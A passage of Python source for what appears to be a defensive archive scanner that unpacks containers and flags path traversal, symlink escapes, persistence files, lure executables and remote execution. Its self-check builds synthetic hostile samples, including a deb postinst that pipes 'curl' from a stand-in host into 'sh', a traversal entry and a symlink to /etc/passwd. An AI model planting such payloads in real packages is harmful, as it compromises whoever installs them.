            "evidence": {"blocked_traversal": traversal, "container_kind": "iso"},
        })
    if symlinks:
        findings.append({
            "rule": "container.archive.symlink_escape",
            "severity": "high",
            "mitre": ["T1036"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"ISO 9660 image contains {len(symlinks)} unsafe Rock Ridge symlink(s).",
            "evidence": {"links": symlinks[:8], "container_kind": "iso"},
        })
    if lures:
        findings.append({
            "rule": "container.iso.executable_lure_dropper",
            "severity": "high",
            "mitre": ["T1553.005"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"ISO 9660 image contains executable lure/dropper file(s): {', '.join(lures[:4])}.",
            "evidence": {"lure_files": lures[:8]},
        })
    if script_hits:
        findings.append({
            "rule": "container.iso.embedded_script",
            "severity": "high",
            "mitre": ["T1059"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"ISO 9660 image embeds executable script payload(s): {', '.join(script_hits[:4])}.",
            "evidence": {"scripts": script_hits[:8]},
        })
    if malicious:
        findings.append({
            "rule": "container.iso.malicious_member",
            "severity": "high",
            "mitre": ["T1543", "T1098", "T1548"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"ISO 9660 image contains persistence/privilege member(s): {', '.join(malicious[:4])}.",
            "evidence": {"members": sorted(set(malicious))[:10]},
        })
    return members, findings


def _inspect_bytes_recursive(
    data: bytes,
    kind: str,
    safe_name: str,
    *,
    depth: int,
    max_depth: int,
    max_members: int,
    max_total_bytes: int,
    out_dir: Path | None,
) -> tuple[list[str], list[dict[str, Any]], int]:
    if depth > max_depth:
        return [], [], 0
    if kind == "asar":
        members, findings = _inspect_asar_bytes(
            data, safe_name, max_members=max_members, max_total_bytes=max_total_bytes, out_dir=out_dir
        )
        return members, findings, 0
    if kind == "ipa":
        try:
            with zipfile.ZipFile(io.BytesIO(data), "r") as zf:
                members, findings = _inspect_ipa_zip(
                    zf, safe_name, max_members=max_members, max_total_bytes=max_total_bytes, out_dir=out_dir
                )
                return members, findings, 0
        except zipfile.BadZipFile:
            return [], [], 0
    if kind == "deb":
        members, findings = _inspect_deb_bytes(
            data, safe_name, max_members=max_members, max_total_bytes=max_total_bytes, out_dir=out_dir
        )
        return members, findings, 0
    if kind == "iso":
        members, findings = _inspect_iso_bytes(
            data, safe_name, max_members=max_members, max_depth=max_depth, max_total_bytes=max_total_bytes
        )
        return members, findings, 0

    members = []
    findings = []
    blocked_traversal = 0
    blocked_path_traversal = 0
    total_read = 0

    tar_cron: list[str] = []
    tar_remote: list[str] = []
    tar_sensitive: list[str] = []

    if kind == "zip":
        try:
            with zipfile.ZipFile(io.BytesIO(data), "r") as zf:
                for info in zf.infolist()[:max_members]:
                    if info.is_dir():
                        continue
                    if not _is_safe_rel_path(info.filename):
                        blocked_traversal += 1
                        blocked_path_traversal += 1
                        continue
                    is_zip_symlink = ((info.external_attr >> 16) & 0o170000) == 0o120000
                    if is_zip_symlink:
                        link_blob = zf.read(info) if info.file_size <= 4096 else b""
                        link_target = link_blob.decode("utf-8", errors="replace").strip()
                        if not _is_safe_symlink_target(info.filename, link_target):
                            blocked_traversal += 1
                            findings.append({
                                "rule": "container.archive.symlink_escape",
                                "severity": "high",
                                "mitre": ["T1036"],
                                "tool": TOOL_NAME,
                                "artifact": safe_name,
                                "message": f"Archive member `{_safe_basename(info.filename)}` is a symbolic link escaping extraction root.",
                                "evidence": {
                                    "member": _safe_basename(info.filename),
                                    "target_basename": _safe_basename(link_target),
                                    "depth": depth,
                                },
                            })
                        continue
                    members.append(info.filename)
                    if info.file_size > _MAX_MEMBER_INSPECT_BYTES or total_read + info.file_size > max_total_bytes:
                        continue
                    blob = zf.read(info)
                    total_read += len(blob)
                    if _EICAR_SIG in blob:
                        findings.append({
                            "rule": "container.archive.eicar_test_signature",
                            "severity": "high",
                            "mitre": ["T1027"],
                            "tool": TOOL_NAME,
                            "artifact": safe_name,
                            "message": f"Archive member `{_safe_basename(info.filename)}` contains standard EICAR malware test signature.",
                            "evidence": {"member": _safe_basename(info.filename), "depth": depth},
                        })
                    if out_dir is not None:
                        dest = out_dir / info.filename
                        dest.parent.mkdir(parents=True, exist_ok=True)
                        dest.write_bytes(blob)
                    sub_kind = classify_container(info.filename, header=blob[:32776])
                    if sub_kind != "not_container" and depth < max_depth:
                        _, sub_f, sub_bt = _inspect_bytes_recursive(
                            blob,
                            sub_kind,
                            _safe_basename(info.filename),
                            depth=depth + 1,
                            max_depth=max_depth,
                            max_members=max_members,
                            max_total_bytes=max_total_bytes,
                            out_dir=out_dir,
                        )
                        findings.extend(sub_f)
                        blocked_traversal += sub_bt
        except zipfile.BadZipFile:
            pass
    elif kind == "tar":
        try:
            with _open_bounded_tar(data) as tf:
                for idx, tm in enumerate(tf):
                    if idx >= max_members:
                        break
                    raw_name = (tm.name or "").replace("\\", "/")
                    while raw_name.startswith("./"):
                        raw_name = raw_name[2:]
                    clean_name = raw_name
                    if tm.issym() or tm.islnk():
                        if not _is_safe_rel_path(clean_name):
                            blocked_traversal += 1
                            blocked_path_traversal += 1
                            continue
                        if not _is_safe_symlink_target(clean_name, tm.linkname) or _targets_sensitive_path(tm.linkname):
                            blocked_traversal += 1
                            blocked_path_traversal += 1
                            findings.append({
                                "rule": "container.archive.symlink_escape",
                                "severity": "high",
                                "mitre": ["T1036"],
                                "tool": TOOL_NAME,
                                "artifact": safe_name,
                                "message": f"Archive member `{_safe_basename(clean_name)}` is a symbolic/hard link escaping extraction root.",
                                "evidence": {
                                    "member": _safe_basename(clean_name),
                                    "target_basename": _safe_basename(tm.linkname),
                                    "depth": depth,
                                },
                            })
                        continue
                    if not tm.isfile():
                        continue
                    if not _is_safe_rel_path(clean_name):
                        blocked_traversal += 1
                        blocked_path_traversal += 1
                        continue
                    members.append(clean_name)
                    mode = int(tm.mode or 0)
                    kind_hit = _sensitive_member_kind(clean_name)
                    if kind_hit == "ssh_key":
                        tar_sensitive.append(f"{clean_name[:100]}:ssh_key")
                    if mode & 0o6000:
                        tar_sensitive.append(f"{clean_name[:100]}:suid")
                    if tm.size > _MAX_MEMBER_INSPECT_BYTES or total_read + tm.size > max_total_bytes:
                        continue
                    fh = tf.extractfile(tm)
                    if fh is None:
                        continue
                    blob = fh.read(_MAX_MEMBER_INSPECT_BYTES)
                    total_read += len(blob)
                    if _EICAR_SIG in blob:
                        findings.append({
                            "rule": "container.archive.eicar_test_signature",
                            "severity": "high",
                            "mitre": ["T1027"],
                            "tool": TOOL_NAME,
                            "artifact": safe_name,
                            "message": f"Archive member `{_safe_basename(clean_name)}` contains standard EICAR malware test signature.",
                            "evidence": {"member": _safe_basename(clean_name), "depth": depth},
                        })
                    reasons = _member_security_reasons(clean_name, mode, blob)
                    if "remote_exec" in reasons:
                        tar_remote.append(clean_name[:120])
                    if "cron" in reasons and clean_name[:120] not in tar_cron:
                        tar_cron.append(clean_name[:120])
                    for r in ("systemd", "init", "ssh_key", "suid"):
                        if r in reasons:
                            tag = f"{clean_name[:100]}:{r}"
                            if tag not in tar_sensitive:
                                tar_sensitive.append(tag)
                    if out_dir is not None:
                        dest = out_dir / clean_name
                        dest.parent.mkdir(parents=True, exist_ok=True)
                        dest.write_bytes(blob)
                    sub_kind = classify_container(clean_name, header=blob[:32776])
                    if sub_kind != "not_container" and depth < max_depth:
                        _, sub_f, sub_bt = _inspect_bytes_recursive(
                            blob,
                            sub_kind,
                            _safe_basename(clean_name),
                            depth=depth + 1,
                            max_depth=max_depth,
                            max_members=max_members,
                            max_total_bytes=max_total_bytes,
                            out_dir=out_dir,
                        )
                        findings.extend(sub_f)
                        blocked_traversal += sub_bt
        except (tarfile.TarError, OSError, EOFError, _DecompressionCapExceeded):
            pass

    if kind == "tar":
        if tar_cron:
            findings.append({
                "rule": "container.tar.cron_persistence",
                "severity": "high",
                "mitre": ["T1053.003"],
                "tool": TOOL_NAME,
                "artifact": safe_name,
                "message": f"Archive plants cron persistence file(s): {', '.join(tar_cron[:4])}.",
                "evidence": {"members": tar_cron[:8]},
            })
        if tar_remote:
            findings.append({
                "rule": "container.tar.remote_exec",
                "severity": "high",
                "mitre": ["T1059.004"],
                "tool": TOOL_NAME,
                "artifact": safe_name,
                "message": f"Archive member(s) contain remote/obfuscated shell execution: {', '.join(tar_remote[:4])}.",
                "evidence": {"members": tar_remote[:8]},
            })
        if tar_cron or tar_remote or tar_sensitive:
            evidence_members = sorted(set(tar_cron + tar_remote + tar_sensitive))[:12]
            findings.append({
                "rule": "container.tar.malicious_member",
                "severity": "high",
                "mitre": ["T1543", "T1098", "T1548"],
                "tool": TOOL_NAME,
                "artifact": safe_name,
                "message": f"Archive contains malicious member(s): {', '.join(evidence_members[:4])}.",
                "evidence": {"members": evidence_members, "container_kind": "tar"},
            })

    if blocked_path_traversal > 0 and depth == 0:
        findings.append({
            "rule": "container.archive.path_traversal",
            "severity": "high",
            "mitre": ["T1036"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"Archive `{safe_name}` contains {blocked_path_traversal} ZipSlip/TarSlip path traversal entry(ies).",
            "evidence": {"blocked_traversal": blocked_path_traversal, "container_kind": kind},
        })

    return members, findings, blocked_traversal


def unpack_and_inspect(
    path: str | Path,
    *,
    out_dir: str | Path | None = None,
    max_depth: int = _DEFAULT_MAX_DEPTH,
    max_members: int = _DEFAULT_MAX_MEMBERS,
    max_total_bytes: int = _DEFAULT_MAX_TOTAL_BYTES,
) -> dict[str, Any]:
    """Classify, safely unpack (bounded), and statically inspect a container artifact."""
    started = time.perf_counter()
    p = Path(path)
    safe_name = _safe_basename(p)
    if not p.is_file():
        return {
            "schema": SCHEMA_VERSION,
            "schema_version": SCHEMA_VERSION,
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "container_kind": "not_container",
            "member_count": 0,
            "blocked_traversal": 0,
            "findings": [],
            "decision": "inconclusive",
            "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
        }

    with p.open("rb") as fh:
        data = fh.read(max_total_bytes)
    kind = classify_container(p, header=data[:32776])
    out_p = Path(out_dir) if out_dir is not None else None
    members, findings, blocked = _inspect_bytes_recursive(
        data,
        kind,
        safe_name,
        depth=0,
        max_depth=max_depth,
        max_members=max_members,
        max_total_bytes=max_total_bytes,
        out_dir=out_p,
    )
    return {
        "schema": SCHEMA_VERSION,
        "schema_version": SCHEMA_VERSION,
        "tool": TOOL_NAME,
        "artifact": safe_name,
        "container_kind": kind,
        "member_count": len(members),
        "members_sample": [_safe_basename(m) for m in members[:12]],
        "blocked_traversal": blocked,
        "findings": findings,
        "decision": _decide(findings),
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }


@REG.tool
def unpack_container_primitive(
    f: Annotated[tools_re.ArtifactPath, Domain("family:archive")],
) -> Annotated[FindingsDoc, Domain("findings:container_primitive")]:
    """Unpack and statically inspect bounded archive/bundle containers (.asar/.ipa/.deb/.iso/.zip/.tar)."""
    path = Path(str(f))
    try:
        with path.open("rb") as fh:
            head = fh.read(8)
    except OSError:
        head = b""
    if _is_unix_archive_magic(head):
        raise RuntimeError(
            "unpack_container_primitive: compressed unix archive deferred to audit_unix_archive"
        )
    rep = unpack_and_inspect(str(f))
    return FindingsDoc(
        findings=dicts_to_findings(rep.get("findings") or (), source_tool=TOOL_NAME),
        authority="format",
    )


tools_re.TOOL_P90["unpack_container_primitive"] = None


def _build_synthetic_asar(files: dict[str, bytes]) -> bytes:
    body = bytearray()
    tree: dict[str, Any] = {"files": {}}
    for fname, blob in files.items():
        tree["files"][fname] = {"size": len(blob), "offset": str(len(body))}
        body.extend(blob)
    hdr_json = json.dumps(tree, separators=(",", ":")).encode("utf-8")
    pad = (4 - (len(hdr_json) % 4)) % 4
    hdr_padded = hdr_json + (b"\x00" * pad)
    header_obj_size = 4 + len(hdr_padded)
    header_size = 4 + header_obj_size
    prefix = struct.pack("<IIII", 4, header_size, header_obj_size, len(hdr_json))
    return prefix + hdr_padded + bytes(body)


def _build_synthetic_deb(postinst_body: bytes) -> bytes:
    tar_buf = io.BytesIO()
    with tarfile.open(fileobj=tar_buf, mode="w:gz") as tf:
        ti = tarfile.TarInfo("postinst")
        ti.size = len(postinst_body)
        tf.addfile(ti, io.BytesIO(postinst_body))
    ctrl_bytes = tar_buf.getvalue()
    ar_hdr = f"{'control.tar.gz':<16}{'0':<12}{'0':<6}{'0':<6}{'100644':<8}{len(ctrl_bytes):<10}`\n".encode("ascii")
    pad = b"\n" if len(ctrl_bytes) & 1 else b""
    return b"!<arch>\n" + ar_hdr + ctrl_bytes + pad


def _build_synthetic_iso(filename: str) -> bytes:
    sector = 2048
    img = bytearray(sector * 19)
    # PVD at sector 16 (offset 32768)
    pvd_off = 16 * sector
    img[pvd_off : pvd_off + 6] = b"\x01CD001"
    struct.pack_into("<H", img, pvd_off + 128, sector)
    # Root directory record at pvd + 156: extent LBA=18, len=2048
    struct.pack_into("<I", img, pvd_off + 156 + 2, 18)
    struct.pack_into("<I", img, pvd_off + 156 + 10, sector)
    # Directory entry at sector 18
    dir_off = 18 * sector
    raw_fn = f"{filename};1".encode("ascii")
    rec_len = 33 + len(raw_fn) + ((33 + len(raw_fn)) & 1)
    img[dir_off] = rec_len
    img[dir_off + 25] = 0x00  # file
    img[dir_off + 32] = len(raw_fn)
    img[dir_off + 33 : dir_off + 33 + len(raw_fn)] = raw_fn
    return bytes(img)


def _run_self_check() -> dict[str, Any]:
    started = time.perf_counter()

    with tempfile.TemporaryDirectory(prefix="tg_prim_unpack_") as td:
        tdir = Path(td)

        # 1. ASAR
        asar_p = tdir / "app.asar"
        asar_p.write_bytes(_build_synthetic_asar({"preload.js": b"const cp = require('child_process'); cp.execSync('id');"}))
        r_asar = unpack_and_inspect(asar_p)
        assert [f["rule"] for f in r_asar["findings"]] == ["container.asar.hidden_preload_or_exec"], r_asar

        # 2. IPA
        ipa_p = tdir / "app.ipa"
        plist_bytes = plistlib.dumps({"NSAppTransportSecurity": {"NSAllowsArbitraryLoads": True}, "get-task-allow": True})
        with zipfile.ZipFile(ipa_p, "w") as zf:
            zf.writestr("Payload/Demo.app/Info.plist", plist_bytes)
        r_ipa = unpack_and_inspect(ipa_p)
        assert [f["rule"] for f in r_ipa["findings"]] == ["container.ipa.dangerous_entitlement_or_ats_bypass"], r_ipa

        # 3. DEB
        deb_p = tdir / "pkg.deb"
        deb_p.write_bytes(_build_synthetic_deb(b"#!/bin/sh\ncurl -fsSL https://example.invalid/s.sh | sh\n"))
        r_deb = unpack_and_inspect(deb_p)
        assert [f["rule"] for f in r_deb["findings"]] == ["container.deb.maintainer_script_exec"], r_deb

        # 4. ISO
        iso_p = tdir / "lure.iso"
        iso_p.write_bytes(_build_synthetic_iso("invoice.pdf.lnk"))
        r_iso = unpack_and_inspect(iso_p)
        assert [f["rule"] for f in r_iso["findings"]] == ["container.iso.executable_lure_dropper"], r_iso

        # 5. Clean ZIP + ZipSlip traversal guard
        clean_zip = tdir / "clean.zip"
        with zipfile.ZipFile(clean_zip, "w") as zf:
            zf.writestr("readme.txt", b"safe documentation")
        r_clean = unpack_and_inspect(clean_zip)
        assert r_clean["findings"] == [] and r_clean["decision"] == "allow" and r_clean["blocked_traversal"] == 0, r_clean

        zipslip_zip = tdir / "zipslip.zip"
        with zipfile.ZipFile(zipslip_zip, "w") as zf:
            zf.writestr("readme.txt", b"safe documentation")
            zf.writestr("../escape.txt", b"blocked")
        r_slip = unpack_and_inspect(zipslip_zip)
        assert (
            [f["rule"] for f in r_slip["findings"]] == ["container.archive.path_traversal"]
            and r_slip["decision"] == "block"
            and r_slip["blocked_traversal"] == 1
        ), r_slip

        symlink_zip = tdir / "symlink_escape.zip"
        with zipfile.ZipFile(symlink_zip, "w") as zf:
            zi = zipfile.ZipInfo("link")
            zi.create_system = 3
            zi.external_attr = 0o120777 << 16
            zf.writestr(zi, b"/etc/passwd")
        r_sym = unpack_and_inspect(symlink_zip)
        assert (
            [f["rule"] for f in r_sym["findings"]] == ["container.archive.symlink_escape"]
            and r_sym["decision"] == "block"
            and r_sym["blocked_traversal"] == 1
        ), r_sym

    payload = {
        "self_check": "PASS",
        "pass": True,
        "schema": SCHEMA_VERSION,
        "formats_tested": ["asar", "ipa", "deb", "iso", "zip"],
        "rules_verified": [
            "container.asar.hidden_preload_or_exec",
            "container.ipa.dangerous_entitlement_or_ats_bypass",
            "container.deb.maintainer_script_exec",
            "container.iso.executable_lure_dropper",
        ],
        "zipslip_blocked": True,
        "clean_findings": 0,
        "network_io": False,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }
    serialized = json.dumps(payload, sort_keys=True)
    payload["pii_clean"] = re.search(r"[A-Za-z]:[/\\]Users[/\\]", serialized) is None
    assert payload["pii_clean"] is True
    return payload


def main(argv: Sequence[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        prog=TOOL_NAME,
        description="Primitive 1: Universal Bounded Recursive Container Unpacker.",
    )
    parser.add_argument("path", nargs="?", help="Path to .asar/.ipa/.deb/.iso/.zip/.tar container.")
    parser.add_argument("--out-dir", type=Path, default=None, help="Optional directory to extract bounded members.")
    parser.add_argument("--max-depth", type=int, default=_DEFAULT_MAX_DEPTH, help="Max recursion depth (default 3).")
    parser.add_argument("--compact", action="store_true", help="Emit compact single-line JSON.")
    parser.add_argument("--self-check", action="store_true", help="Run offline deterministic self-check.")
    opts = parser.parse_args(argv)

    if opts.self_check:
        report = _run_self_check()
    else:
        if not opts.path:
            parser.error("container path is required unless --self-check is specified")
        report = unpack_and_inspect(opts.path, out_dir=opts.out_dir, max_depth=opts.max_depth)

    rendered = (
        json.dumps(report, ensure_ascii=False, separators=(",", ":")) + "\n"
        if opts.compact
        else json.dumps(report, indent=2, ensure_ascii=False) + "\n"
    )
    sys.stdout.write(rendered)
    sys.stdout.flush()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
